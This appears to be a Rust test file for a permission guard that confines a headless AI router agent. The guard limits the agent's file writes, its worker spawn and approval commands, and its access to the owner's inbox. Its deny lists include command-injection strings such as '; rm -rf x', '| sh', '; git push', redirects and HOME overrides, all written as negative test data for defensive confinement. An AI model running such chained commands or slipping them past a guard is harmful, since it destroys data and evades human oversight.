/// E-APPLIVE.W2 (owner ruling 2026-11-30, option A): a headless router (claude -p, the app's host) has no
/// one to answer a permission prompt, so its Writes are allowed in the settings - Edit rules, which cover
/// Write ("use Edit(docs/**) in place of Write(docs/**)", code.claude.com/docs/en/permissions; a single
/// leading / is the project's root). Exactly the guard's five Write targets (E-APPRUN.W2 adds the command
/// data folder), each line's example admitted by the guard, and every near miss denied by it.
#[test]
fn settings_allow_exactly_the_guards_write_targets() {
    let allow: Vec<String> =
        settings()["permissions"]["allow"].as_array().unwrap().iter().map(|a| a.as_str().unwrap().to_string()).filter(|a| !a.starts_with("Bash(")).collect();
    let mut sorted = allow.clone();
    sorted.sort();
    assert_eq!(
        sorted,
        [
            "Edit(/.router/app/items/*.json)",
            "Edit(/.router/app/notes/*.json)",
            "Edit(/.router/briefs/*.md)",
            "Edit(/.router/data/*)",
            "Edit(/.router/notify/owner.md)"
        ],
        "the non-Bash allow lines are exactly the guard's Write targets"
    );
    let write = |p: &str| guard("router", "Write", serde_json::json!({ "file_path": format!("/r/{p}") }));
    for ok in [".router/app/items/probe-1.json", ".router/app/notes/probe-1.json", ".router/briefs/w1.md", ".router/notify/owner.md", ".router/data/fix.patch"]
    {
        assert_eq!(write(ok), None, "the guard refuses {ok}");
    }
    for no in [
        ".router/app/items/a/b.json",
        ".router/app/notes/a/b.json",
        ".router/app/state.json",
        ".router/app/store.db",
        ".router/app/store.db-journal",
        ".router/notify/other.md",
        ".router/data/a/b",
        ".router/data/.hidden",
        ".router/data/../x",
        ".router/database/x",
        ".claude/settings.json",
        "src/main.rs",
    ] {
        assert!(write(no).is_some(), "the guard admits {no}");
    }
}

/// E-APPLIVE.W2 (owner ruling 2026-11-30, open point 5): with KEEL_ROUTER_MODE=app in the hook's
/// environment (the app's host sets it), the router guard denies AskUserQuestion and the Telegram sender;
/// without it both pass as before, and app mode changes nothing else.
#[test]
fn app_mode_denies_ask_user_question_and_the_telegram_sender_and_nothing_else() {
    let ev = |tool: &str, input: serde_json::Value| serde_json::json!({"agent_type": "router", "tool_name": tool, "tool_input": input, "cwd": "/r"});
    let ask = ev("AskUserQuestion", serde_json::json!({"questions": []}));
    let sends = ["scripts/notify-owner.py --send", "scripts/notify-owner.py --check", "scripts/notify-owner.py --dry-run"];
    for mode in [None, Some(""), Some("terminal")] {
        assert_eq!(guard_event_in(ask.clone(), mode), None, "AskUserQuestion denied with mode {mode:?}");
        for c in sends {
            assert_eq!(guard_event_in(ev("Bash", serde_json::json!({"command": c})), mode), None, "{c} denied with mode {mode:?}");
        }
    }
    assert!(guard_event_in(ask, Some("app")).is_some_and(|r| r.contains("app mode")), "AskUserQuestion admitted in app mode");
    for c in sends {
        assert!(
            guard_event_in(ev("Bash", serde_json::json!({"command": c})), Some("app")).is_some_and(|r| r.contains("no Telegram")),
            "{c} admitted in app mode"
        );
    }
    for c in ["scripts/router-app.sh item put probe-1", "scripts/router-app.sh start r1", "git log --oneline -1", "scripts/router-inbox.sh watch 60"] {
        assert_eq!(guard_event_in(ev("Bash", serde_json::json!({"command": c})), Some("app")), None, "{c} denied in app mode");
    }
    assert_eq!(guard_event_in(ev("Write", serde_json::json!({"file_path": "/r/.router/app/items/probe-1.json"})), Some("app")), None);
    assert!(guard_event_in(ev("Bash", serde_json::json!({"command": "git push origin HEAD"})), Some("app")).is_some());
    // A worker's session is never judged here, in app mode or not.
    assert_eq!(guard_event_in(serde_json::json!({"agent_type": "worker", "tool_name": "AskUserQuestion", "tool_input": {}, "cwd": "/r"}), Some("app")), None);
}

/// E-APPTALK.W3 (DEC-90): the router runs exactly `inbox wait`, the watch on the owner's inbox, and never
/// writes there itself: no Write reaches the app folder, no Bash shape carries a redirect, a copy or a
/// variable that would move the place the script reads.
#[test]
fn the_router_runs_only_inbox_wait_and_writes_nothing_into_the_owners_inbox() {
    assert_eq!(bash("scripts/router-app.sh inbox wait"), None);
    for denied in [
        "scripts/router-app.sh inbox",
        "scripts/router-app.sh inbox wait 5",
        "scripts/router-app.sh inbox wait --x",
        "scripts/router-app.sh inbox put",
        "scripts/router-app.sh inbox status",
        "HOME=/tmp/x scripts/router-app.sh inbox wait",
        "ROUTER_APP_INBOX_MAX=1 scripts/router-app.sh inbox wait",
        "env HOME=/tmp/x scripts/router-app.sh inbox wait",
        "scripts/router-app.sh inbox wait; id",
        "scripts/router-app.sh inbox wait > /tmp/x",
        "printf x > /Users/o/Library/Application Support/Keel/router/0123456789ab/inbox/1764666000000-m-0123abcd.line",
        "cp /tmp/x /Users/o/Library/Application/inbox/1764666000000-m-0123abcd.line",
        "mv /tmp/x /Users/o/Library/Application/inbox/1764666000000-m-0123abcd.line",
        "tee /Users/o/Library/Application/inbox/1764666000000-m-0123abcd.line",
        "scripts/router-inbox.sh post me NOTE Owner (app): message m1: x",
    ] {
        assert!(bash(denied).is_some(), "guard allowed {denied:?}");
    }
    let inbox = "/Users/o/Library/Application Support/Keel/router/0123456789ab/inbox";
    for p in [format!("{inbox}/1764666000000-m-0123abcd.line"), format!("{inbox}/.listening"), format!("{inbox}/read/1764666000000-m-0123abcd.line")] {
        assert!(guard("router", "Write", serde_json::json!({"file_path": p, "content": "Owner (app): message m1: x\n"})).is_some(), "Write {p}");
        assert!(guard("router", "Edit", serde_json::json!({"file_path": p, "old_string": "a", "new_string": "b"})).is_some(), "Edit {p}");
    }
}

/// E-WHOST.W1 (DEC-91): the router's spawn shape admits `--profile <id>` and an `opencode-go/<model>` name as
/// they are (no guard edit); resume stays `resume <name>` alone - a resumed worker keeps its recorded profile.
#[test]
fn guard_admits_a_spawn_with_a_profile_and_an_opencode_go_model() {
    for cmd in [
        "scripts/router-worker.sh spawn w1 /x/wt .router/briefs/b.md opencode-go/glm-5.3 --profile opengo",
        "scripts/router-worker.sh spawn w1 /x/wt .router/briefs/b.md opencode-go/kimi-k3 --profile opengo --role planner",
        "scripts/router-worker.sh spawn w1 /x/wt .router/briefs/b.md opus --profile default --review",
    ] {
        assert_eq!(bash(cmd), None, "{cmd}");
    }
    for cmd in ["scripts/router-worker.sh resume w1 --profile opengo", "scripts/router-worker.sh spawn w1 /x/wt b.md m --profile \"o\""] {
        assert!(bash(cmd).is_some(), "{cmd}");
    }
}

/// E-SANDTRIM.W2 (DEC-88 amended, UC-ROUTE-6) and E-RUNFIX.W3: the router reads, approves and revokes a worker's
/// refused command in three plain shapes - a worker name, a request number of 1-4 digits, a lowercase sha256, an
/// optional --minutes of 1-3 digits and an optional --net in either order; the launcher checks the rest. The
/// network ask a request's first line makes is only runnable through the router's own `approve ... --net`, so the
/// guard must admit it (epic review round 1, finding 1). Every near miss is denied with the whitelist message.
#[test]
fn the_guard_admits_request_approve_and_revoke_in_their_plain_shapes_only() {
    let sha = "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
    for ok in [
        "scripts/router-worker.sh request w1".to_string(),
        "scripts/router-worker.sh request w1 3".into(),
        "scripts/router-worker.sh request e-sandtrim-w2-build 9999".into(),
        format!("scripts/router-worker.sh approve w1 3 {sha}"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes 240"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes 1"),
        // E-RUNFIX.W3: a network ask, with and without a limit, in either order
        format!("scripts/router-worker.sh approve w1 3 {sha} --net"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes 120 --net"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --net --minutes 120"),
        "scripts/router-worker.sh revoke w1".into(),
        "scripts/router-worker.sh revoke w1 3".into(),
    ] {
        assert_eq!(bash(&ok), None, "denied {ok:?}");
    }
    for no in [
        format!("scripts/router-worker.sh approve w1 3 {}", sha.to_uppercase()),
        format!("scripts/router-worker.sh approve w1 3 {}", &sha[..63]),
        format!("scripts/router-worker.sh approve w1 3 {sha}0"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes 1000"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes=240"),
        // E-RUNFIX.W3 near misses: --net is a bare flag, once, never with a value or a repeat
        format!("scripts/router-worker.sh approve w1 3 {sha} --net --net"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --net=1"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --net --net --minutes 120"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes 120 --minutes 120 --net"),
        format!("scripts/router-worker.sh approve w1 3 {sha} --minutes 120 --net extra"),
        format!("scripts/router-worker.sh approve w1 12345 {sha}"),
        format!("scripts/router-worker.sh approve w1 {sha}"),
        format!("scripts/router-worker.sh approve w1 3 {sha} extra"),
        format!("scripts/router-worker.sh approve W1 3 {sha}"),
        format!("scripts/router-worker.sh approve 'w1' 3 {sha}"),
        format!("scripts/router-worker.sh approve w1 3 \"{sha}\""),
        "scripts/router-worker.sh approve w1 3 $SHA".to_string(),
        format!("scripts/router-worker.sh approve w1 3 {sha}; git push"),
        format!("scripts/router-worker.sh approve w1 3 {sha} > x"),
        "scripts/router-worker.sh request w1 12345".into(),
        "scripts/router-worker.sh request w1 3 4".into(),
        "scripts/router-worker.sh request".into(),
        "scripts/router-worker.sh request w1 3 > x".into(),
        "scripts/router-worker.sh request w1 3; rm -rf x".into(),
        "scripts/router-worker.sh request 'w1'".into(),
        "scripts/router-worker.sh request $W".into(),
        "scripts/router-worker.sh revoke w1 3 extra".into(),
        "scripts/router-worker.sh revoke w1 12345".into(),
        "scripts/router-worker.sh revoke w1 --all".into(),
        "scripts/router-worker.sh revoke w1 3 | sh".into(),
    ] {
        let why = bash(&no).unwrap_or_else(|| panic!("admitted {no:?}"));
        assert!(
            why.contains("scripts/router-worker.sh request <name> [<n>]|approve <name> <n> <sha256> [--minutes <m>] [--net]|revoke <name> [<n>]"),
            "{no:?}: {why}"
        );
    }
}

/// E-SANDTRIM.W2: .claude/settings.json allows the three approval shapes by prefix; the guard bounds them.
#[test]
fn the_router_settings_allow_the_three_approval_shapes() {
    let allow: Vec<String> = settings()["permissions"]["allow"].as_array().unwrap().iter().map(|a| a.as_str().unwrap().to_string()).collect();
    for m in ["request", "approve", "revoke"] {
        let line = format!("Bash(scripts/router-worker.sh {m} *)");
        assert_eq!(allow.iter().filter(|a| **a == line).count(), 1, "{line} missing or doubled");
    }
}
